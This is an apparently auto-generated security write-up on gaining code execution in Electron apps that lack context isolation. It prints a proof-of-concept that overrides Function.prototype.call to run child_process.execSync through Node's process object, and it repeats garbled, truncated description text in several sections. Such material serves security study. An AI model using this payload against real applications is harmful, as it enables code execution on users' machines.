# Electron contextIsolation RCE via Electron internal code

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C766E2648397CA35`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/pentesting-web/electron-desktop-apps/electron-contextisolation-rce-via-electron-internal-code.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/electron-desktop-apps/electron-contextisolation-rce-via-electron-internal-code.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Example from https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=41 "exit" event listener is always set by the internal code when de page loading is started. This event is emitted just before navigation: {% embed url="https://github.com/electron/electron/blob/664c184fcb98bb5b4b6b569553e7f7339d3ba4c5/lib/common/asar.js#L30-L36" %} https://github.com/nodejs/node/blob/8a44289089a08b7b19fa3c4651b5f1f5d1edd71b/bin/events.js#L156-L231 -- No longer exists Then it goes here: Where "self" is Node's process object: The process object has a references to "require" function: As the handler.call is going to receive the process object we can overwrite it

## Concept

Example from https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=41 "exit" event listener is always set by the internal code when de page loading is started. This event is emitted just before navigation: {% embed url="https://github.com/electron/electron/blob/664c184fcb98bb5b4b6b569553e7f7339d3ba4c5/lib/common/asar.js#L30-L36" %} https://github.com/nodejs/node/blob/8a44289089a08b7b19fa3c4651b5f1f5d1edd71b/bin/events.js#L156-L231 -- No longer exists Then it goes here: Where "self" is Node's process object: The process object has a references to "require" function: As the handler.call is going to receive the process object we can overwrite it

## Objective

Reproduce the documented solution for Electron contextIsolation RCE via Electron internal code and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Example 1
- Example 1 (command 2)

## Phases

### analysis: Example 1

Example from https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=41 "exit" event listener is always set by the internal code when de page loading is started. This event is emitted just before navigation: {% embed url="https://github.com/electron/electron/blob/664c184fcb98bb5b4b6b569553e7f7339d3ba4c5/lib/common/asar.js#L30-L36" %} https://github.com/nodejs/node/blob/8a44289089a08b7b19fa3c4651b5f1f5d1edd71b/bin/events.js#L156-L231 -- No longer exi

```javascript
process.on('exit', function (){
    for (let p in cachedArchives) {
        if (!hasProp.call(cachedArchives, p)) continue
        cachedArchives[p].destroy()
    }
})
```

**Expected:** process.mainModule.require

### analysis: Example 1 (command 2)

Example from https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=41 "exit" event listener is always set by the internal code when de page loading is started. This event is emitted just before navigation: {% embed url="https://github.com/electron/electron/blob/664c184fcb98bb5b4b6b569553e7f7339d3ba4c5/lib/common/asar.js#L30-L36" %} https://github.com/nodejs/node/blob/8a44289089a08b7b19fa3c4651b5f1f5d1edd71b/bin/events.js#L156-L231 -- No longer exi

Documented artifact:

Function.prototype.call = function(process){
    process.mainModule.require('child_process').execSync('calc');
}
location.reload();//Trigger the "exit" event

**Expected:** process.mainModule.require

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/pentesting-web/electron-desktop-apps/electron-contextisolation-rce-via-electron-internal-code.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/electron-desktop-apps/electron-contextisolation-rce-via-electron-internal-code.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
